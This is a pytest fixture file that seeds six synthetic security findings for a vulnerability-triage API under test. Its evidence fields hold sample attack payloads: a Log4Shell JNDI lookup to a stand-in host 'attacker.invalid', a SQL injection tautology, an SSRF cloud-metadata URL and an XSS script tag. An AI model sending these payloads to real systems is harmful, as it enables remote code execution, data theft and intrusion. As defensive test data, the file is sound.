"""Pytest-only fixture bootstrap so production ships without seed findings while tests remain self-contained."""

from __future__ import annotations

import pytest

from api.server import runner, state
from models import EnrichedFinding, SecurityFinding


_PYTEST_FIXTURE_FINDINGS = [
    {
        "id": "SEC-001",
        "title": "Apache Log4j2 Remote Code Execution (Log4Shell)",
        "category": "CVE",
        "severity": "CRITICAL",
        "cve_id": "CVE-2021-44228",
        "cvss_score": 10.0,
        "asset": "api.payments.example.com",
        "endpoint": "/api/v1/login",
        "component": "log4j-core 2.14.1",
        "discovery_tool": "Trivy SCA",
        "timestamp": "2026-01-15T10:00:00Z",
        "evidence": {
            "package": "log4j-core",
            "version": "2.14.1",
            "payload": "${jndi:ldap://attacker.invalid/a}",
        },
        "metadata": {"environment": "production", "tags": ["rce", "critical-infrastructure"]},
    },
    {
        "id": "SEC-002",
        "title": "Unauthenticated SQL Injection on Order Search",
        "category": "SQL Injection",
        "severity": "CRITICAL",
        "cvss_score": 9.8,
        "asset": "portal.example.com",
        "endpoint": "/api/orders/search",
        "discovery_tool": "OWASP ZAP",
        "timestamp": "2026-01-15T10:05:00Z",
        "evidence": {"parameter": "order_id", "payload": "' OR '1'='1"},
        "metadata": {"environment": "production", "tags": ["sqli"]},
    },
    {
        "id": "SEC-003",
        "title": "Unauthenticated Internal Redis Instance",
        "category": "Security Misconfiguration",
        "severity": "CRITICAL",
        "cvss_score": 9.4,
        "asset": "cache-session.internal",
        "endpoint": "6379/tcp",
        "discovery_tool": "Cloud CSPM",
        "timestamp": "2026-01-15T10:10:00Z",
        "evidence": {"port": 6379, "service": "redis", "missing_auth_check": True},
        "metadata": {"environment": "production", "tags": ["internal"]},
    },
    {
        "id": "SEC-004",
        "title": "Server-Side Request Forgery Exposing Cloud Metadata",
        "category": "SSRF",
        "severity": "HIGH",
        "cvss_score": 8.6,
        "asset": "worker-node.internal",
        "endpoint": "/internal/fetch",
        "discovery_tool": "Nuclei",
        "timestamp": "2026-01-15T10:15:00Z",
        "evidence": {"parameter": "url", "payload": "http://169.254.169.254/latest/meta-data/"},
        "metadata": {"environment": "production", "tags": ["ssrf"]},
    },
    {
        "id": "SEC-005",
        "title": "Customer PII Backup Exposure in Public Object Storage",
        "category": "Data Exposure",
        "severity": "CRITICAL",
        "cvss_score": 9.5,
        "asset": "s3.customer-exports.example.com",
        "endpoint": "/exports/customers.csv",
        "discovery_tool": "Cloud CSPM",
        "timestamp": "2026-01-15T10:20:00Z",
        "evidence": {"bucket": "customer-exports", "public_acl": True},
        "metadata": {"environment": "production", "tags": ["pii-leak"]},
    },
    {
        "id": "SEC-006",
        "title": "Reflected Cross-Site Scripting in Staging Admin Console",
        "category": "XSS",
        "severity": "MEDIUM",
        "cvss_score": 6.1,
        "asset": "staging-web.internal",
        "endpoint": "/search",
        "discovery_tool": "OWASP ZAP",
        "timestamp": "2026-01-15T10:25:00Z",
        "evidence": {"parameter": "q", "reflection_snippet": "<script>alert(1)</script>"},
        "metadata": {"environment": "staging", "tags": ["xss"]},
    },
]


@pytest.fixture(scope="session", autouse=True)
def _seed_test_findings_when_empty() -> None:
    """Populate synthetic API test findings during pytest when data/findings.json is empty."""
    if state:
        return
    for raw in _PYTEST_FIXTURE_FINDINGS:
        finding = SecurityFinding.model_validate(raw)
        intel_dict, prio_dict = runner.enrich_threat_intel(finding)
        state[finding.id] = EnrichedFinding(
            finding=finding,
            analysis=None,
            threat_intel=intel_dict,
            prioritization=prio_dict,
        )
